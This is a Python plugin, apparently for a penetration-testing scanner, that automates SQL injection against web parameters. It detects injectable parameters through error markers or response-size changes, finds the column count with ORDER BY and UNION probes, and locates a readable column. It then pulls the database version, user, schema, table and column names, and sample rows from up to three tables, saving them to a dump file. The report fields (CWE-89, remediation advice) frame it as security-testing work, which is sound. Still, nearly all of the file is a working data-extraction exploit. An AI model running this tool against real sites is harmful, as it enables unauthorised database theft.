"""SQL injection, carried through to the data.

Two break signals are accepted: a database error, or a structural change that a
closing payload reverses. The second matters because plenty of PHP endpoints
swallow the driver error and only return a shorter page or a 500. Three comment
shapes are tried in turn, since a single one does not work everywhere.

The column count is measured against two references instead of the page itself:
AND 1=1 yields rows, AND 1=2 yields none. A valid ORDER BY lands near the first,
an invalid one near the second, so a swallowed error no longer looks like a
success. A marker UNION is the fallback.

Then the readable column is located, and version, schema name, user, table names,
column names and a few rows are pulled. Every exit writes a trace to
sqli-break.txt so a failed run can be read instead of guessed at.

The endpoint list is only a hint: when the crawl produced nothing, the target URL
from the run configuration is used.
"""

from __future__ import annotations

import re
from pathlib import Path
from urllib.parse import parse_qsl, quote, urlencode, urlsplit, urlunsplit

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity

MAX_ENDPOINTS = 4
MAX_PARAMS = 10
MAX_COLUMNS = 30
MAX_TABLES = 12
MAX_ROWS = 5

COMMENTS = ("-- -", "#", "/* - */")

MARKERS = (
    "you have an error in your sql syntax",
    "sql syntax",
    "warning: mysql",
    "mysqli_sql_exception",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "syntax error at or near",
    "pg_query(",
    "sqlite3.operationalerror",
    "sqlstate[",
    "ora-0",
    "unknown column",
)
SPACE = " "
SEP = "~"


def _marker(text: str) -> str:
    low = text.lower()
    for marker in MARKERS:
        if marker in low:
            return marker
    return ""


def _size(res) -> int:
    body = getattr(res, "body", None)
    if body:
        return len(body)
    return len(getattr(res, "text", "") or "")


def _changed(base, other) -> bool:
    if other.status >= 500 and base.status < 500:
        return True
    first, second = _size(base), _size(other)
    if first < 200:
        return False
    return abs(second - first) > max(80, first * 0.25)


def _restored(base, other) -> bool:
    if other.status != base.status:
        return False
    first, second = _size(base), _size(other)
    return abs(second - first) <= max(40, first * 0.10)


def _rebuild(url: str, name: str, value: str) -> str:
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rebuilt = [(key, value if key == name else old) for key, old in pairs]
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(rebuilt, quote_via=quote), ""))


def _value(url: str, name: str) -> str:
    for key, value in parse_qsl(urlsplit(url).query, keep_blank_values=True):
        if key == name:
            return value
    return ""


def _extract(text: str):
    found = re.findall(re.escape(SEP) + "([^" + re.escape(SEP) + "]*)" + re.escape(SEP), text)
    return [item.strip() for item in found if item.strip()]


def _artifact(ctx: PocContext, name: str, text: str) -> None:
    for attr in ("write_artifact", "artifact", "save_artifact"):
        method = getattr(ctx, attr, None)
        if callable(method):
            try:
                method(name, text)
                return
            except Exception:
                continue
    try:
        folder = Path("poc_out")
        folder.mkdir(parents=True, exist_ok=True)
        (folder / name).write_text(text, "utf-8")
    except OSError:
        pass


class SqliDump(PocPlugin):
    id = "poc.sqli_dump"
    name = "SQL injection (extraction)"
    description = "Confirms the break, then reads version, schema, tables and rows."
    version = "1.5.0"
    order = 42
    needs = ("crawl",)

    def run(self, ctx: PocContext) -> None:
        targets = [item.url for item in ctx.endpoints() if item.params]
        own = ctx.config.get("url")
        if isinstance(own, str) and own and own not in targets:
            targets.insert(0, own)

        diag = []
        for url in targets[:MAX_ENDPOINTS]:
            found = self._break(ctx, url, diag)
            if found is None:
                continue
            name, quote_char, base, mode, comment = found
            try:
                self._exploit(ctx, url, name, quote_char, base, mode, comment, diag)
            finally:
                _artifact(ctx, "sqli-break.txt", "\n".join(diag))
            return

        _artifact(ctx, "sqli-break.txt", "\n".join(diag) or "no candidate")
        ctx.emit(
            title="No injectable parameter found by extraction",
            severity=Severity.INFO, status=Status.OBSERVED, confidence="low",
            category="poc.sqli", url=str(own or ""), method="GET",
            evidence="\n".join(diag[:40]),
            description="Every parameter of every candidate endpoint was tried "
                        "with an opening quote and none produced a database error "
                        "or a reversible change.",
            impact="Nothing to extract on these endpoints.",
            remediation="Add a parameter or a login if the surface is behind one.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "extraction"])

    # -- discovery ------------------------------------------------------- #

    def _break(self, ctx: PocContext, url: str, diag: list):
        base = ctx.http.get(url)
        if base is None or base.blocked or base.error or base.status >= 400:
            diag.append("BASE " + url + " -> "
                        + str(getattr(base, "status", "?"))
                        + " " + str(_size(base) if base is not None else 0))
            return None
        if _marker(base.text):
            diag.append("BASE already carries a marker")
            return None

        names = [k for k, _ in parse_qsl(urlsplit(url).query,
                                        keep_blank_values=True)][:MAX_PARAMS]
        for name in names:
            original = _value(url, name)
            for quote_char in ("'", '"', ""):
                broken = ctx.http.get(_rebuild(url, name, original + quote_char))
                if broken is None or broken.blocked or broken.error:
                    continue

                mode = ""
                if _marker(broken.text):
                    mode = "error"
                elif _changed(base, broken):
                    mode = "delta"
                if not mode:
                    diag.append(name + quote_char + " base=" + str(base.status)
                                + "/" + str(_size(base)) + " got="
                                + str(broken.status) + "/" + str(_size(broken))
                                + " no-change")
                    continue

                for comment in COMMENTS:
                    healed = ctx.http.get(
                        _rebuild(url, name,
                                 original + quote_char + comment))
                    if healed is None or healed.error or healed.blocked:
                        continue
                    if _restored(base, healed):
                        diag.append(name + quote_char + " mode=" + mode
                                    + " comment=" + repr(comment) + " healed="
                                    + str(healed.status) + "/"
                                    + str(_size(healed)) + " MATCH")
                        return name, quote_char, base, mode, comment
                    if mode == "error" and not _marker(healed.text):
                        diag.append(name + quote_char + " mode=" + mode
                                    + " comment=" + repr(comment)
                                    + " marker-gone MATCH")
                        return name, quote_char, base, mode, comment
                diag.append(name + quote_char + " mode=" + mode
                            + " no comment healed")
        return None

    # -- extraction ------------------------------------------------------ #

    def _union(self, url: str, name: str, original: str, quote_char: str,
               select: str, comment: str) -> str:
        payload = (f"{original}{quote_char}{SPACE}AND 1=2{SPACE}UNION{SPACE}"
                   f"SELECT{SPACE}{select}{comment}")
        return _rebuild(url, name, payload)

    def _refs(self, ctx: PocContext, url: str, name: str, original: str,
              quote_char: str, comment: str):
        on = ctx.http.get(_rebuild(
            url, name, f"{original}{quote_char}{SPACE}AND 1=1{comment}"))
        off = ctx.http.get(_rebuild(
            url, name, f"{original}{quote_char}{SPACE}AND 1=2{comment}"))
        if on is None or off is None or on.error or off.error:
            return 0, 0
        return _size(on), _size(off)

    def _width(self, ctx: PocContext, url: str, name: str, original: str,
               quote_char: str, comment: str, diag: list) -> int:
        on_size, off_size = self._refs(ctx, url, name, original, quote_char,
                                       comment)
        diag.append("refs on=" + str(on_size) + " off=" + str(off_size))

        if on_size and off_size and abs(on_size - off_size) > 30:
            width = 0
            for count in range(1, MAX_COLUMNS + 1):
                probe = ctx.http.get(_rebuild(
                    url, name,
                    f"{original}{quote_char}{SPACE}ORDER BY {count}{comment}"))
                if probe is None or probe.error or probe.blocked:
                    break
                distance_on = abs(_size(probe) - on_size)
                distance_off = abs(_size(probe) - off_size)
                if distance_off < distance_on:
                    break
                width = count
            if width:
                diag.append("width " + str(width) + " by order-ref")
                return width

        cell = f"0x{SEP.encode().hex()}"
        for count in range(1, MAX_COLUMNS + 1):
            cells = [cell] * count
            probe = ctx.http.get(self._union(url, name, original, quote_char,
                                             ",".join(cells), comment))
            if probe is None or probe.error or probe.blocked:
                continue
            if SEP in probe.text:
                diag.append("width " + str(count) + " by marker")
                return count

        diag.append("width unknown")
        return 0

    def _text_column(self, ctx: PocContext, url: str, name: str,
                     original: str, quote_char: str, width: int,
                     comment: str) -> int:
        for index in range(width):
            cells = ["NULL"] * width
            cells[index] = f"0x{SEP.encode().hex()}"
            probe = ctx.http.get(self._union(url, name, original, quote_char,
                                             ",".join(cells), comment))
            if probe is None or probe.error or probe.blocked:
                continue
            if SEP in probe.text:
                return index
        return -1

    def _read(self, ctx: PocContext, url: str, name: str, original: str,
              quote_char: str, width: int, index: int, expression: str,
              comment: str) -> str:
        cells = ["NULL"] * width
        cells[index] = (f"CONCAT(0x{SEP.encode().hex()},{expression},"
                        f"0x{SEP.encode().hex()})")
        probe = ctx.http.get(self._union(url, name, original, quote_char,
                                         ",".join(cells), comment))
        if probe is None or probe.error or probe.blocked:
            return ""
        values = _extract(probe.text)
        return values[0] if values else ""

    def _exploit(self, ctx: PocContext, url: str, name: str, quote_char: str,
                 base, mode: str, comment: str, diag: list) -> None:
        original = _value(url, name)
        width = self._width(ctx, url, name, original, quote_char, comment, diag)
        if not width:
            ctx.emit(
                title=f"SQL injection in '{name}' but column count failed",
                severity=Severity.HIGH, status=Status.LIKELY, confidence="medium",
                category="poc.sqli", url=url, method="GET",
                evidence=ctx.evidence_block(base, base) + "\n\n=== trace ===\n"
                         + "\n".join(diag),
                description=f"Parameter '{name}' breaks with a quote ({mode} "
                            f"signal) but no column count could be established.",
                impact="The parameter reaches the query; extraction needs a "
                       "manual column count.",
                remediation="Use prepared statements.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", name])
            return

        index = self._text_column(ctx, url, name, original, quote_char, width,
                                  comment)
        diag.append("width " + str(width) + " text-col " + str(index))
        if index < 0:
            ctx.emit(
                title=f"SQL injection in '{name}', UNION renders but no text column",
                severity=Severity.HIGH, status=Status.LIKELY, confidence="medium",
                category="poc.sqli", url=url, method="GET",
                evidence=ctx.evidence_block(base, base) + "\n\n=== trace ===\n"
                         + "\n".join(diag),
                description=f"Parameter '{name}' breaks and a UNION with {width} "
                            f"columns renders, but none of them returns text.",
                impact="The parameter reaches the query; the readable column "
                       "still has to be located.",
                remediation="Use prepared statements.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", name])
            return

        def read(expression: str) -> str:
            return self._read(ctx, url, name, original, quote_char, width, index,
                              expression, comment)

        version = read("@@version")
        schema = read("DATABASE()")
        user = read("USER()")
        tables_raw = read("GROUP_CONCAT(TABLE_NAME SEPARATOR 0x2c) FROM "
                          "information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE()")
        tables = [item for item in tables_raw.split(",") if item.strip()][:MAX_TABLES]

        report = [f"parameter : {name}", f"quote     : {quote_char or 'none'}",
                  f"comment   : {comment}", f"signal    : {mode}",
                  f"columns   : {width}", f"text col  : {index}",
                  f"version   : {version}", f"database  : {schema}",
                  f"user      : {user}", f"tables    : {', '.join(tables)}", ""]

        for table in tables[:3]:
            columns_raw = read(
                "GROUP_CONCAT(COLUMN_NAME SEPARATOR 0x2c) FROM "
                "information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() "
                f"AND TABLE_NAME=0x{table.encode().hex()}")
            columns = [item for item in columns_raw.split(",") if item.strip()]
            report.append(f"[{table}] {', '.join(columns)}")
            if not columns:
                continue
            picked = columns[:4]
            for offset in range(MAX_ROWS):
                row = read(
                    "CONCAT_WS(0x7c," + ",".join(picked) + ") FROM "
                    f"`{table}` LIMIT {offset},1")
                if not row:
                    break
                report.append(f"  {row}")
            report.append("")

        body = "\n".join(report)
        _artifact(ctx, "sqli-dump.txt", body)

        ctx.emit(
            title=f"SQL injection in '{name}' extracts database content",
            severity=Severity.CRITICAL, status=Status.CONFIRMED, confidence="high",
            category="poc.sqli",
            url=self._union(url, name, original, quote_char, "NULL" * width,
                            comment),
            method="GET",
            evidence=ctx.evidence_block(base, base) + "\n\n=== extraction ===\n" + body,
            description=f"Parameter '{name}' is concatenated into the query. "
                        f"A UNION with {width} columns renders, and column "
                        f"{index} returns text, so the result set is readable.",
            impact=f"Backend {version or 'database'} as {user or 'the app user'}, "
                   f"schema {schema or '?'}, {len(tables)} table(s) listed.",
            remediation="Use prepared statements for every parameter and drop "
                        "the driver error output from production responses.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "union", "extraction"])
